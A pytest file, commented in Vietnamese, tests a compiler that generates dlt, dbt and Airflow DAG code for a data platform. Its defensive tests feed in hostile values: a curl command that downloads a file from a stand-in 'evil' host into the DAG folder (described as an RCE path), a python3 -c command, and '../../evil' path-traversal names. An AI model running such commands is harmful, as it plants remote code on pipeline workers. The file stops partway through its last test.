"""Test compiler: dlt/dbt/dag + compile_workspace (Task 4).

Sau review: các assertion substring cũ không bắt được lỗi cú pháp hay giá trị sai lệch khi quote style đổi. File này dùng
ast.parse để verify code sinh ra PARSE ĐƯỢC thật (không chỉ chứa substring mong đợi),
và ast.literal_eval để verify giá trị round-trip chính xác qua !r-escaping — kể cả
với input thù địch (dấu ngoặc kép, xuống dòng) mà theo thiết kế cũ sẽ vỡ cú pháp."""
import ast
import re
from pathlib import Path

import pytest
import yaml

from app.bundle.schema import (DagSpec, ModelSpec, ResourceDoc, SourceSpec, SystemSpec,
                                WorkspaceDoc)
from app.bundle.validator import validate_workspace
from app.compiler import compile_workspace
from app.compiler.dag_compiler import compile_dag
from app.compiler.dbt_compiler import compile_dbt_model, compile_sources_yml
from app.compiler.dlt_compiler import compile_dlt_source


def _source_spec(**kw):
    base = dict(source_type="mysql", connection="mysql_orders", table="orders",
                primary_key="id", incremental_key="updated_at", write_disposition="merge")
    base.update(kw)
    return SourceSpec(**base)


def _parse_ok(code: str) -> ast.Module:
    """ast.parse code; nếu SyntaxError, pytest sẽ báo lỗi kèm traceback đầy đủ."""
    return ast.parse(code)


def _find_calls(code: str, func_name: str) -> list[ast.Call]:
    """Tìm mọi ast.Call gọi tới func_name (theo tên attribute hoặc tên hàm cuối cùng)."""
    tree = ast.parse(code)
    return [n for n in ast.walk(tree) if isinstance(n, ast.Call)
            and (getattr(n.func, "attr", None) == func_name or getattr(n.func, "id", None) == func_name)]


def _kwarg_node(call: ast.Call, name: str) -> ast.AST:
    for kw in call.keywords:
        if kw.arg == name:
            return kw.value
    raise AssertionError(f"kwarg '{name}' không tìm thấy trong call {ast.dump(call.func)}")


def _kwarg_literal(call: ast.Call, name: str):
    node = _kwarg_node(call, name)
    if isinstance(node, ast.IfExp):
        return ast.literal_eval(node.orelse)
    return ast.literal_eval(node)


def _joined_str_literal_text(node: ast.AST) -> str:
    """Ghép các đoạn Constant trong 1 f-string (ast.JoinedStr) hoặc chuỗi nối BinOp lại thành text."""
    if isinstance(node, ast.Constant):
        return str(node.value)
    if isinstance(node, ast.JoinedStr):
        return "".join(str(v.value) for v in node.values if isinstance(v, ast.Constant))
    if isinstance(node, ast.BinOp):
        return _joined_str_literal_text(node.left) + _joined_str_literal_text(node.right)
    return ""


def _find_call_by_kwarg_literal(code: str, func_name: str, kwarg: str, value):
    for call in _find_calls(code, func_name):
        try:
            if _kwarg_literal(call, kwarg) == value:
                return call
        except (AssertionError, ValueError):
            continue
    raise AssertionError(f"không tìm thấy {func_name}(..., {kwarg}={value!r})")


# ---------------------------------------------------------------------------
# compile_dlt_source
# ---------------------------------------------------------------------------

def test_compile_dlt_source_uses_sql_database_and_unique_pipeline():
    code = compile_dlt_source(_source_spec(), name="orders")
    _parse_ok(code)
    assert "sql_table" in code                      # dlt declarative source, không stub _fetch
    assert "password" not in code.lower()

    sql_table_call = _find_calls(code, "sql_table")[0]
    assert _kwarg_literal(sql_table_call, "table") == "orders"

    pipeline_call = _find_calls(code, "pipeline")[0]
    assert _kwarg_literal(pipeline_call, "pipeline_name") == "orders"  # unique per source name
    assert _kwarg_literal(pipeline_call, "dataset_name") == "raw"

    # credential qua env PLATFORM_CONN_<NAME>, không hardcode — os.environ[<repr>]
    environ_subscript = next(
        n for n in ast.walk(ast.parse(code))
        if isinstance(n, ast.Subscript) and getattr(n.value, "attr", None) == "environ"
    )
    assert ast.literal_eval(environ_subscript.slice) == "PLATFORM_CONN_MYSQL_ORDERS"


def test_compile_dlt_source_supports_test_mode_smoke():
    code = compile_dlt_source(_source_spec(), name="orders")
    _parse_ok(code)
    assert "def ingest(test_mode: bool = False)" in code
    # count_rows=True bắt buộc: mặc định add_limit đếm số BATCH, không phải số dòng
    assert ".add_limit(100, count_rows=True)" in code
    assert "orders__smoke" in code
    assert "raw_smoke" in code


def test_compile_dag_passes_test_mode_and_skips_dbt():
    spec = DagSpec(dag_id="daily_elt_sales", schedule="@daily", dlt_sources=["mysql"])
    code = compile_dag(spec, default_dag_id="daily_elt_sales")
    _parse_ok(code)
    # Hành vi (đọc conf["test"], truyền test_mode, skip dbt ở smoke mode) nay nằm ở
    # platform_runtime và được test trực tiếp trong test_platform_runtime.py — DAG chỉ
    # còn khai báo. Ở đây chỉ khoá phần khai báo đó.
    assert "from platform_runtime import" in code
    assert "make_dlt_callable('mysql', BUILD_DIR)" in code
    # không còn tàn dư bash: nhánh skip cũ dùng `echo ...; exit 0` nên Airflow ghi nhận
    # SUCCESS cho task thực chất không làm gì.
    assert "exit 0" not in code


def test_compile_dlt_source_dest_table_defaults_to_table_and_sets_apply_hints():
    code = compile_dlt_source(_source_spec(table="orders"), name="orders")
    apply_hints_call = _find_calls(code, "apply_hints")[0]
    assert _kwarg_literal(apply_hints_call, "table_name") == "orders"
    assert _kwarg_literal(apply_hints_call, "primary_key") == "id"
    assert _kwarg_literal(apply_hints_call, "write_disposition") == "merge"


def test_dlt_compiler_injects_ingested_at_and_schema_contract():
    spec = _source_spec(table="orders")
    code = compile_dlt_source(spec, name="orders")
    _parse_ok(code)
    assert "_tag_ingested_at" in code
    assert "_ingested_at" in code
    assert "add_map" in code
    assert "schema_contract" in code
    apply_hints_call = _find_calls(code, "apply_hints")[0]
    schema_contract = _kwarg_literal(apply_hints_call, "schema_contract")
    assert schema_contract == {"data_type": "freeze"}

    # Kiểm tra cả filesystem source
    from app.bundle.schema import SourceSpec
    fs_spec = SourceSpec(source_type="filesystem", file_format="csv", file_glob="*.csv", dest_table="sales_targets")
    fs_code = compile_dlt_source(fs_spec, name="filesystem_sales_targets")
    _parse_ok(fs_code)
    assert "_tag_ingested_at" in fs_code
    assert "_ingested_at" in fs_code
    assert "schema_contract" in fs_code


def test_compile_dlt_source_dest_table_overrides_physical_table_name():
    code = compile_dlt_source(_source_spec(table="customers", dest_table="customers_de"),
                               name="customers_de")
    sql_table_call = _find_calls(code, "sql_table")[0]
    apply_hints_call = _find_calls(code, "apply_hints")[0]
    assert _kwarg_literal(sql_table_call, "table") == "customers"       # bảng nguồn thật
    assert _kwarg_literal(apply_hints_call, "table_name") == "customers_de"  # bảng đích


def test_compile_dlt_source_escapes_hostile_string_values():
    spec = _source_spec(table='a"b', source_schema='a"b', incremental_key='a"b',
                         dest_table="c\nd")
    code = compile_dlt_source(spec, name="orders")
    _parse_ok(code)

    sql_table_call = _find_calls(code, "sql_table")[0]
    assert _kwarg_literal(sql_table_call, "table") == 'a"b'
    assert _kwarg_literal(sql_table_call, "schema") == 'a"b'

    incremental_node = _kwarg_node(sql_table_call, "incremental")
    assert isinstance(incremental_node, ast.Call)
    assert ast.literal_eval(incremental_node.args[0]) == 'a"b'

    apply_hints_call = _find_calls(code, "apply_hints")[0]
    assert _kwarg_literal(apply_hints_call, "table_name") == "c\nd"


def test_compile_dlt_source_omits_schema_kwarg_when_unset():
    code = compile_dlt_source(_source_spec(source_schema=None), name="orders")
    _parse_ok(code)
    sql_table_call = _find_calls(code, "sql_table")[0]
    assert all(kw.arg != "schema" for kw in sql_table_call.keywords)


def test_compile_dlt_source_incremental_none_when_unset():
    code = compile_dlt_source(_source_spec(incremental_key=None), name="orders")
    _parse_ok(code)
    sql_table_call = _find_calls(code, "sql_table")[0]
    assert _kwarg_node(sql_table_call, "incremental").value is None  # ast.Constant(None)


@pytest.mark.parametrize("bad_name", ["../../evil", "mysql-orders", "orders/bad"])
def test_compile_dlt_source_rejects_unsafe_name_backstop(bad_name):
    with pytest.raises(ValueError):
        compile_dlt_source(_source_spec(), name=bad_name)


# ---------------------------------------------------------------------------
# compile_dbt_model / compile_sources_yml
# ---------------------------------------------------------------------------

def test_compile_dbt_model_layer_schema_tests():
    sql, schema_yml = compile_dbt_model(
        ModelSpec(layer="staging", materialized="view", sql="select 1 as id",
                  tests={"id": ["not_null", "unique"]}), "stg_orders")
    assert sql.strip().startswith("select 1")
    parsed = yaml.safe_load(schema_yml)
    assert parsed["version"] == 2
    model = parsed["models"][0]
    assert model["name"] == "stg_orders"
    assert model["config"]["materialized"] == "view"
    assert model["config"]["schema"] == "staging"
    assert (
        {"name": "id", "data_tests": ["not_null", "unique"]} in model["columns"]
        or {"name": "id", "tests": ["not_null", "unique"]} in model["columns"]
    )


def test_compile_dbt_model_materialized_omitted_when_not_set_explicitly():
    _, schema_yml = compile_dbt_model(ModelSpec(layer="facts", sql="select 1"), "fct_orders")
    config = yaml.safe_load(schema_yml)["models"][0]["config"]
    assert "materialized" not in config
    assert config["schema"] == "dwh"


def test_compile_dbt_model_materialized_included_when_set_explicitly():
    _, schema_yml = compile_dbt_model(
        ModelSpec(layer="facts", materialized="table", sql="select 1"), "fct_orders")
    config = yaml.safe_load(schema_yml)["models"][0]["config"]
    assert config["materialized"] == "table"


def test_compile_dbt_model_rejects_unsafe_name_backstop():
    with pytest.raises(ValueError):
        compile_dbt_model(ModelSpec(layer="staging", sql="select 1"), "../../evil")


def test_compile_sources_yml_uses_dest_table_for_same_named_tables_from_different_sources():
    specs = [
        ("customers_de", _source_spec(connection="mysql_orders", table="customers",
                                       dest_table="customers_de")),
        ("customers_fr", _source_spec(connection="mysql_orders", table="customers",
                                       dest_table="customers_fr")),
    ]
    parsed = yaml.safe_load(compile_sources_yml(specs))
    names = {t["name"] for t in parsed["sources"][0]["tables"]}
    assert names == {"customers_de", "customers_fr"}
    assert "customers" not in names


def test_compile_sources_yml_includes_freshness_and_source_tests():
    from app.bundle.schema import SourceSpec
    specs = [
        ("orders", SourceSpec(source_type="mysql", table="orders", primary_key="order_id", incremental_key="updated_at")),
        ("order_items", SourceSpec(source_type="mysql", table="order_items", primary_key=["order_item_id", "order_id"])),
    ]
    yml_str = compile_sources_yml(specs)
    raw_doc = yaml.safe_load(yml_str)
    source = raw_doc["sources"][0]
    assert source["name"] == "raw"
    assert source["schema"] == "raw"
    assert "loaded_at_field" in source
    assert "freshness" in source

    tables = {t["name"]: t for t in source["tables"]}
    assert "orders" in tables
    assert "order_items" in tables

    # Single PK -> unique + not_null
    orders_cols = {c["name"]: c for c in tables["orders"].get("columns", [])}
    assert "order_id" in orders_cols
    assert "unique" in orders_cols["order_id"]["tests"]
    assert "not_null" in orders_cols["order_id"]["tests"]

    # Composite PK -> not_null on each column
    items_cols = {c["name"]: c for c in tables["order_items"].get("columns", [])}
    assert "order_item_id" in items_cols and "not_null" in items_cols["order_item_id"]["tests"]
    assert "order_id" in items_cols and "not_null" in items_cols["order_id"]["tests"]



# ---------------------------------------------------------------------------
# compile_dag
# ---------------------------------------------------------------------------

def test_compile_dag_airflow3_imports_and_shape():
    spec = DagSpec(dag_id="daily_elt_sales", schedule="@daily", dlt_sources=["navision", "mysql"])
    code = compile_dag(spec, "daily_elt_sales")
    _parse_ok(code)
    assert "daily_elt_sales" in code
    assert "dlt_navision" in code and "dlt_mysql" in code
    # dbt build đã bao gồm test -> không sinh task dbt_test riêng
    assert "dbt_build" in code and "refresh_notify" in code
    assert 'task_id="dbt_test"' not in code
    assert "timezone.utc" in code


def test_compile_dag_dbt_target_path_is_in_shared_workspace_not_tmp():
    """target-path phải nằm trong volume workspace (mount ở CẢ worker lẫn platform-api).

    Bản cũ ghi vào /tmp/dbt-target trên worker — platform-api không đọc được, nên phải
    in run_results.json ra stdout rồi quét ngược log để lấy lại. Ghi vào workspace thì
    API đọc thẳng file.
    """
    import platform_runtime

    spec = DagSpec(dag_id="daily_elt_sales", schedule="@daily", dlt_sources=["mysql"])
    code = compile_dag(spec, "daily_elt_sales")
    _parse_ok(code)
    # không còn tàn dư của bản bash cũ trong DAG
    assert "/tmp/dbt-target" not in code
    assert "$AIRFLOW_CTX_DAG_RUN_ID" not in code

    target = platform_runtime.dbt_target_dir("daily_elt_sales", "manual__x")
    assert target == platform_runtime.workspace_dir() / "runs" / "daily_elt_sales" / "manual__x"
    # target không được nằm trong BUILD_DIR (read-only theo version, và sẽ bị GC)
    assert "BUILD_DIR / \"runs\"" not in code


def test_compile_dag_ast_imports_match_airflow3_no_legacy_operators_path():
    spec = DagSpec(dag_id="daily_elt_sales", schedule="@daily", dlt_sources=["navision", "mysql"])
    code = compile_dag(spec, "daily_elt_sales")
    tree = ast.parse(code)
    import_froms = {(n.module, tuple(a.name for a in n.names))
                    for n in ast.walk(tree) if isinstance(n, ast.ImportFrom)}
    assert ("airflow.sdk", ("DAG",)) in import_froms
    assert ("airflow.providers.standard.operators.python", ("PythonOperator",)) in import_froms
    # BashOperator không còn được import: dbt và notify đều chạy bằng Python runner,
    # nên DAG sinh ra không còn bất kỳ đường thực thi shell nào.
    assert not any(m == "airflow.providers.standard.operators.bash" for m, _ in import_froms)
    assert not any(m and m.startswith("airflow.operators") for m, _ in import_froms)


def test_compile_dag_ast_task_dependency_shape():
    spec = DagSpec(dag_id="daily_elt_sales", schedule="@daily", dlt_sources=["navision", "mysql"])
    code = compile_dag(spec, "daily_elt_sales")
    tree = ast.parse(code)
    with_stmt = next(n for n in ast.walk(tree) if isinstance(n, ast.With))
    last_stmt = with_stmt.body[-1]
    assert isinstance(last_stmt, ast.Expr) and isinstance(last_stmt.value, ast.BinOp)

    # [dlt_navision, dlt_mysql] >> dbt_build >> refresh_notify
    node = last_stmt.value
    depth = 0
    while isinstance(node, ast.BinOp):
        depth += 1
        node = node.left
    assert depth == 2
    assert isinstance(node, ast.List)
    assert [elt.id for elt in node.elts] == ["dlt_navision", "dlt_mysql"]


def test_compile_dag_empty_dlt_sources_still_parses():
    spec = DagSpec(dag_id="daily_elt_sales", schedule="@daily", dlt_sources=[])
    code = compile_dag(spec, "daily_elt_sales")
    tree = _parse_ok(code)
    with_stmt = next(n for n in ast.walk(tree) if isinstance(n, ast.With))
    last_stmt = with_stmt.body[-1]
    assert isinstance(last_stmt, ast.Expr)
    assert "dbt_build >> refresh_notify" in code


def test_compile_dag_ingestion_only_mode():
    # 1. Multiple sources Ingestion-Only
    spec_multi = DagSpec(dag_id="ingest_multi", schedule="@hourly", dlt_sources=["orders", "events"], no_dbt=True)
    code_multi = compile_dag(spec_multi, "ingest_multi")
    _parse_ok(code_multi)
    assert "dbt_build" not in code_multi
    assert "dbt_test" not in code_multi
    assert "[dlt_orders, dlt_events] >> refresh_notify" in code_multi

    # 2. Single source Ingestion-Only
    spec_single = DagSpec(dag_id="ingest_single", schedule="@hourly", dlt_sources=["orders"], no_dbt=True)
    code_single = compile_dag(spec_single, "ingest_single")
    _parse_ok(code_single)
    assert "dbt_build" not in code_single
    assert "dbt_test" not in code_single
    assert "dlt_orders >> refresh_notify" in code_single


def test_compile_dag_transform_only_with_selector():
    spec = DagSpec(dag_id="transform_sales", schedule="@daily", dlt_sources=[], dbt_selector="tag:sales")
    code = compile_dag(spec, "transform_sales")
    _parse_ok(code)
    assert "dlt_sales" not in code
    assert "dlt_tasks" not in code
    assert "make_dbt_callable(\n            \"build\", 'tag:sales'" in code
    assert "dbt_build >> refresh_notify" in code


def test_compile_dag_refresh_targets_resolve_model_ancestors_without_tag():
    spec = DagSpec(
        dag_id="refresh_sales", schedule="*/15 * * * *",
        refresh_targets=["mart_regional_sales", "mart_product_performance"],
    )
    code = compile_dag(spec, "refresh_sales")
    _parse_ok(code)
    assert "make_dbt_callable(\n            \"build\", '+mart_regional_sales +mart_product_performance'" in code
    assert "tag:" not in code


def test_compile_dag_downstream_selector():
    spec = DagSpec(
        dag_id="elt_orders",
        schedule="@daily",
        dlt_sources=["orders"],
        dbt_selector="source:raw.orders_navision+ source:raw.customers_navision+",
    )
    code = compile_dag(spec, "elt_orders")
    _parse_ok(code)
    assert "dlt_orders" in code
    # selector giờ là ĐỐI SỐ Python của runner, không còn nối vào chuỗi bash
    assert ("make_dbt_callable(\n            \"build\", "
            "'source:raw.orders_navision+ source:raw.customers_navision+'") in code
    assert "dlt_orders >> dbt_build >> refresh_notify" in code



def test_compile_dag_rejects_notify_command_that_is_not_echo():
    """notify_command không còn được chạy qua shell -> mọi lệnh khác `echo` bị chặn.

    Bản cũ nhúng nguyên văn chuỗi này vào bash_command của BashOperator. Vì worker mount
    ./workspace quyền rw và dag-processor scan build/dags/, một notify_command dạng
    `curl -o .../build/dags/x.py http://...` là RCE dù không chứa shell metachar nào.
    """
    for hostile in [
        'curl -d "{"text":"done"}" https://hook',
        "curl -o /opt/platform/workspace/current/build/dags/x.py http://evil/x.py",
        "python3 -c 'import os'",
    ]:
        spec = DagSpec(dag_id="daily_elt_sales", schedule="@daily",
                       dlt_sources=["mysql"], notify_command=hostile)
        with pytest.raises(ValueError):
            compile_dag(spec, "daily_elt_sales")


def test_compile_dag_notify_echo_becomes_log_message_not_shell():
    spec = DagSpec(dag_id="daily_elt_sales", schedule="@daily", dlt_sources=["mysql"],
                   notify_command="echo 'sales refresh done'")
    code = compile_dag(spec, "daily_elt_sales")
    _parse_ok(code)
    assert "make_notify_callable(" in code
    assert "'message': 'sales refresh done'" in code
    # refresh_notify không còn là BashOperator -> không có đường chạy shell nào trong DAG
    assert 'task_id="refresh_notify"' in code
    assert "BashOperator" not in code


def test_compile_dag_notify_webhook_requires_https():
    from app.bundle.schema import NotifySpec
    ok = DagSpec(dag_id="d", dlt_sources=["mysql"],
                 notify=NotifySpec(type="webhook", url="https://hook.example.com/x"))
    code = compile_dag(ok, "d")
    _parse_ok(code)
    assert "'type': 'webhook'" in code
    assert "https://hook.example.com/x" in code

    bad = DagSpec(dag_id="d", dlt_sources=["mysql"],
                  notify=NotifySpec(type="webhook", url="http://insecure.example.com/x"))
    with pytest.raises(ValueError):
        compile_dag(bad, "d")


def test_compile_dag_escapes_hostile_schedule_and_dag_id():
    spec = DagSpec(dag_id="d", schedule='0 3 * * * # "quoted"', dlt_sources=["mysql"])
    code = compile_dag(spec, "d")
    _parse_ok(code)
    dag_call = _find_calls(code, "DAG")[0]
    assert _kwarg_literal(dag_call, "schedule") == '0 3 * * * # "quoted"'


def test_compile_dag_rejects_kebab_case_dlt_source_name_backstop():
    spec = DagSpec(schedule="@daily", dlt_sources=["mysql-orders"])
    with pytest.raises(ValueError):
        compile_dag(spec, "daily_elt_sales")


def test_compile_dag_rejects_unsafe_dag_id_backstop():
    with pytest.raises(ValueError):
        compile_dag(DagSpec(schedule="@daily", dlt_sources=["mysql"]), "../../evil")
    with pytest.raises(ValueError):
        compile_dag(DagSpec(schedule="@daily", dlt_sources=["mysql"], dag_id="../../evil"), "daily_elt_sales")


# ---------------------------------------------------------------------------
# compile_workspace
# ---------------------------------------------------------------------------

def test_compile_workspace_paths_and_dbt_scaffold():
    ws = WorkspaceDoc(resources=[
        ResourceDoc(kind="dlt_source", metadata={"name": "orders"},
                    spec={"source_type": "mysql", "connection": "mysql_orders", "table": "orders",
                          "primary_key": "id"}),
        ResourceDoc(kind="dbt_model", metadata={"name": "stg_orders"},
                    spec={"layer": "staging", "sql": "select 1"}),
        ResourceDoc(kind="dag", metadata={"name": "daily_elt_sales"},
                    spec={"dlt_sources": ["orders"]}),
    ])
    out = compile_workspace(ws)
    assert "dags/daily_elt_sales.py" in out
    assert "sources/orders.py" in out            # flattened sources/{name}.py
    assert "sources/__init__.py" in out
    assert "dbt/models/staging/stg_orders.sql" in out
    assert "dbt/models/staging/stg_orders.yml" in out
    assert "dbt/models/sources.yml" in out       # compiled sources.yml
    assert "dbt/macros/generate_schema_name.sql" in out
    assert "profile: archetype" in out["dbt/dbt_project.yml"]


def test_compile_workspace_all_py_outputs_parse_across_optional_field_matrix():
    ws = WorkspaceDoc(resources=[
        ResourceDoc(kind="dlt_source", path="a.yaml", metadata={"name": "orders"},
                    spec={"source_type": "mysql", "connection": "mysql_orders", "table": "orders",
                          "source_schema": "dbo", "primary_key": "id",
                          "incremental_key": "updated_at", "dest_table": "orders_dest"}),
        ResourceDoc(kind="dlt_source", path="b.yaml", metadata={"name": "products"},
                    spec={"source_type": "mysql", "connection": "mysql_orders", "table": "products",
                          "write_disposition": "append"}),
        ResourceDoc(kind="dbt_model", path="c.yaml", metadata={"name": "stg_orders"},
                    spec={"layer": "staging", "sql": "select 1"}),
        ResourceDoc(kind="dag", path="d.yaml", metadata={"name": "daily_elt_sales"},
                    spec={"dlt_sources": ["orders", "products"], "dag_id": "daily_elt_sales_full"}),
        ResourceDoc(kind="dag", path="e.yaml", metadata={"name": "nightly_elt_sales"},
                    spec={"dlt_sources": [], "dag_id": "nightly_elt_sales_empty"}),
    ])
    out = compile_workspace(ws)
    py_paths = [p for p in out if p.endswith(".py")]
    assert len(py_paths) >= 4
    for path in py_paths:
        _parse_ok(out[path])


def test_compile_workspace_rejects_path_traversal_metadata_name():
    ws = WorkspaceDoc(resources=[
        ResourceDoc(kind="dlt_source", path="evil.yaml", metadata={"name": "../../evil"},
                    spec={"source_type": "mysql", "connection": "mysql_orders", "table": "orders",
                          "primary_key": "id"}),
    ])
    with pytest.raises(ValueError):
        compile_workspace(ws)


def test_compile_workspace_detects_duplicate_dbt_model_output_path():
    ws = WorkspaceDoc(resources=[
        ResourceDoc(kind="dbt_model", path="models/staging/stg_orders.yaml",
                    metadata={"name": "stg_orders"},
                    spec={"layer": "staging", "sql": "select 1"}),
        ResourceDoc(kind="dbt_model", path="models/staging/stg_orders_dup.yaml",
                    metadata={"name": "stg_orders"},
                    spec={"layer": "staging", "sql": "select 2"}),
    ])
    with pytest.raises(ValueError, match="stg_orders"):
        compile_workspace(ws)


def test_compile_workspace_detects_duplicate_dag_output_path():
    ws = WorkspaceDoc(resources=[
        ResourceDoc(kind="dag", path="a.yaml", metadata={"name": "daily_elt"},
                    spec={"dlt_sources": []}),
        ResourceDoc(kind="dag", path="b.yaml", metadata={"name": "daily_elt"},
                    spec={"dlt_sources": []}),
    ])
    with pytest.raises(ValueError, match="daily_elt"):
        compile_workspace(ws)


def test_generate_schema_name_macro_byte_identical_to_repo():
    from app.compiler.dbt_compiler import GENERATE_SCHEMA_NAME_MACRO
    candidates = [
        Path("/opt/dbt/macros/generate_schema_name.sql"),
        Path("/srv/dbt/macros/generate_schema_name.sql"),
        Path(__file__).resolve().parent.parent.parent / "dbt" / "macros" / "generate_schema_name.sql",
        Path(__file__).resolve().parent.parent.parent / "backend" / "dbt" / "macros" / "generate_schema_name.sql",
    ]
    original = None
    for c in candidates:
        try:
            if c.exists():
                original = c.read_text()
                break
        except Exception:
            pass
    if original is not None:
        assert GENERATE_SCHEMA_NAME_MACRO == original


# ---------------------------------------------------------------------------
# validator
# ---------------------------------------------------------------------------

def test_validator_flags_merge_without_primary_key():
    ws = WorkspaceDoc(system=SystemSpec(), resources=[
        ResourceDoc(kind="dlt_source", path="a.yaml", metadata={"name": "orders"},
                    spec={"source_type": "mysql", "connection": "mysql_orders", "table": "orders"}),
    ])
    errors = validate_workspace(ws, known_connections={"mysql_orders"})
    assert any("primary_key" in e and "merge" in e for e in errors)


def test_validator_allows_append_without_primary_key():
    ws = WorkspaceDoc(system=SystemSpec(), resources=[
        ResourceDoc(kind="dlt_source", path="a.yaml", metadata={"name": "orders"},
                    spec={"source_type": "mysql", "connection": "mysql_orders", "table": "orders",
                          "write_disposition": "append"}),
    ])
    errors = validate_workspace(ws, known_connections={"mysql_orders"})
    assert errors == []


def test_validator_allows_shared_dest_table():
    ws = WorkspaceDoc(system=SystemSpec(), resources=[
        ResourceDoc(kind="dlt_source", path="a.yaml", metadata={"name": "orders_de"},
                    spec={"source_type": "mysql", "connection": "mysql_orders", "table": "customers",
                          "primary_key": "id"}),
        ResourceDoc(kind="dlt_source", path="b.yaml", metadata={"name": "orders_fr"},
                    spec={"source_type": "mysql", "connection": "mysql_orders", "table": "customers",
                          "primary_key": "id"}),
    ])
    errors = validate_workspace(ws, known_connections={"mysql_orders"})
    assert errors == []


def test_validator_allows_same_table_name_with_distinct_dest_table():
    ws = WorkspaceDoc(system=SystemSpec(), resources=[
        ResourceDoc(kind="dlt_source", path="a.yaml", metadata={"name": "orders_de"},
                    spec={"source_type": "mysql", "connection": "mysql_orders", "table": "customers",
                          "primary_key": "id", "dest_table": "customers_de"}),
        ResourceDoc(kind="dlt_source", path="b.yaml", metadata={"name": "orders_fr"},
                    spec={"source_type": "mysql", "connection": "mysql_orders", "table": "customers",
                          "primary_key": "id", "dest_table": "customers_fr"}),
    ])
    errors = validate_workspace(ws, known_connections={"mysql_orders"})
    assert errors == []


def test_validator_flags_path_traversal_metadata_name():
    ws = WorkspaceDoc(system=SystemSpec(), resources=[
        ResourceDoc(kind="dlt_source", path="a.yaml", metadata={"name": "../../evil"},
                    spec={"source_type": "mysql", "connection": "mysql_orders", "table": "t",
                          "primary_key": "id"}),
    ])
    errors = validate_workspace(ws, known_connections={"mysql_orders"})
    assert any("metadata.name" in e for e in errors)


def test_validator_flags_invalid_dag_id_pattern():
    ws = WorkspaceDoc(system=SystemSpec(), resources=[
        ResourceDoc(kind="dag", path="b.yaml", metadata={"name": "daily"},
                    spec={"dlt_sources": [], "dag_id": "bad-id"}),
    ])
    errors = validate_workspace(ws, known_connections=set())
    assert any("dag_id" in e for e in errors)


def test_validator_flags_invalid_dlt_sources_entry_pattern():
    ws = WorkspaceDoc(system=SystemSpec(), resources=[
        ResourceDoc(kind="dlt_source", path="a.yaml", metadata={"name": "mysql-orders"},
                    spec={"source_type": "mysql", "connection": "mysql_orders", "table": "t",
                          "primary_key": "id"}),
        ResourceDoc(kind="dag", path="b.yaml", metadata={"name": "daily"},
                    spec={"dlt_sources": ["mysql-orders"]}),
    ])
    errors = validate_workspace(ws, known_connections={"mysql_orders"})
    assert any("metadata.name" in e and "mysql-orders" in e for e in errors)
    assert any("dlt_sources entry" in e for e in errors)


def test_compiled_dag_enforces_max_active_runs_and_timeout():
    from app.compiler.dag_compiler import compile_dag
    from app.bundle.schema import DagSpec
    spec = DagSpec(
        dag_id="daily_elt_sales",
        schedule="@daily",
        catchup=False,
        dlt_sources=["app_events"],
    )
    dag_code = compile_dag(spec, "daily_elt_sales")
    assert "max_active_runs=1" in dag_code
    assert "dagrun_timeout=timedelta(hours=2)" in dag_code
    assert "from datetime import datetime, timedelta, timezone" in dag_code


def test_compile_workspace_singular_test_matcher():
    ws = WorkspaceDoc(system=SystemSpec(), resources=[])
    entries = {
        "tests/assert_positive.sql": b"select * from {{ ref('test') }} where amount < 0",
        "models/tests/not_a_test.sql": b"select 1",
    }
    compiled = compile_workspace(ws, entries=entries)
    assert "dbt/tests/assert_positive.sql" in compiled
    assert "dbt/tests/not_a_test.sql" not in compiled


def test_compile_sources_yml_deduplicates_shared_dest_tables():
    from app.compiler.dbt_compiler import compile_sources_yml
    from app.bundle.schema import SourceSpec
    specs = [
        ("src1", SourceSpec(source_type="mysql", table="orders", dest_table="shared_orders")),
        ("src2", SourceSpec(source_type="postgres", table="orders_pg", dest_table="shared_orders")),
    ]
    yml_str = compile_sources_yml(specs)
    raw_doc = yaml.safe_load(yml_str)
    tables = [t["name"] for t in raw_doc["sources"][0]["tables"]]
    assert tables == ["shared_orders"]


def test_smoke_run_uses_isolated_pipelines_dir_that_is_cleaned_up():
    """Smoke phải có thư mục state RIÊNG, xoá sau mỗi lần chạy.

    Nếu dùng chung pipelines_dir với production: một lần smoke fail để lại "pending load
    package", và lần chạy KẾ TIẾP của cùng pipeline nạp lại package cũ đó thay vì dữ liệu
    mới (dlt in rõ "The data you passed to the run function will not be extracted").
    Hậu quả trên UI: khai báo sai primary_key -> bấm Test Run -> thấy lỗi -> sửa spec ->
    Apply -> bấm lại -> VẪN đúng lỗi cũ. Đã reproduce trực tiếp trên worker.
    """
    for code in (
        compile_dlt_source(_source_spec(table="orders"), name="orders"),
        compile_dlt_source(
            SourceSpec(source_type="filesystem", file_format="csv", file_glob="*.csv"),
            name="fs_src"),
        compile_dlt_source(SourceSpec(source_type="python", code_file="sources/custom/x.py"),
                           name="py_src"),
    ):
        _parse_ok(code)
        assert "_smoke_pipelines_dir()" in code
        assert '"pipelines_dir": smoke_dir' in code
        # phải dọn, kể cả khi run raise
        assert "finally:" in code
        assert "shutil.rmtree(smoke_dir, ignore_errors=True)" in code


def test_production_run_keeps_default_pipelines_dir():
    """Production KHÔNG được đổi: retry pending package là hành vi đúng cho luồng thật."""
    code = compile_dlt_source(_source_spec(table="orders"), name="orders")
    assert "smoke_dir = _smoke_pipelines_dir() if test_mode else None" in code


def test_compile_bi_dashboard_resolves_refs_and_generates_json():
    import json
    from app.bundle.schema import BiDashboardSpec, DashboardTabSpec, DashboardCardSpec, CuratedModelSpec
    from app.compiler.bi_compiler import compile_bi_dashboard

    spec = BiDashboardSpec(
        engine="metabase",
        title="Trung Tâm Phân Tích Bán Lẻ",
        description="Dashboard mẫu bán lẻ",
        collection="Retail Analytics",
        curated_models=[
            CuratedModelSpec(name="Mô Hình KPI", ref="mart_kpi", pinned=True)
        ],
        tabs=[
            DashboardTabSpec(
                name="TongQuan",
                title="Tổng Quan",
                cards=[
                    DashboardCardSpec(
                        name="Doanh Thu",
                        display="scalar",
                        query="SELECT SUM(rev) FROM {{ ref('mart_kpi') }}"
                    ),
                    DashboardCardSpec(
                        name="Bảng Chi Tiết",
                        display="table",
                        model_ref="mart_kpi"
                    )
                ]
            )
        ]
    )
    res_str = compile_bi_dashboard(spec, "retail_studio", model_layer_map={"mart_kpi": "mart"})
    data = json.loads(res_str)
    assert data["slug"] == "retail_studio"
    assert data["name"] == "Trung Tâm Phân Tích Bán Lẻ"
    assert data["curated_models"][0]["target_relation"] == "mart.mart_kpi"
    assert data["tabs"][0]["cards"][0]["query"] == "SELECT SUM(rev) FROM mart.mart_kpi"
    assert data["tabs"][0]["cards"][1]["query"] == "SELECT * FROM mart.mart_kpi"


def test_compile_workspace_includes_bi_dashboards():
    import json
    from app.bundle.schema import ResourceDoc, DocMetadata, WorkspaceDoc, SystemSpec

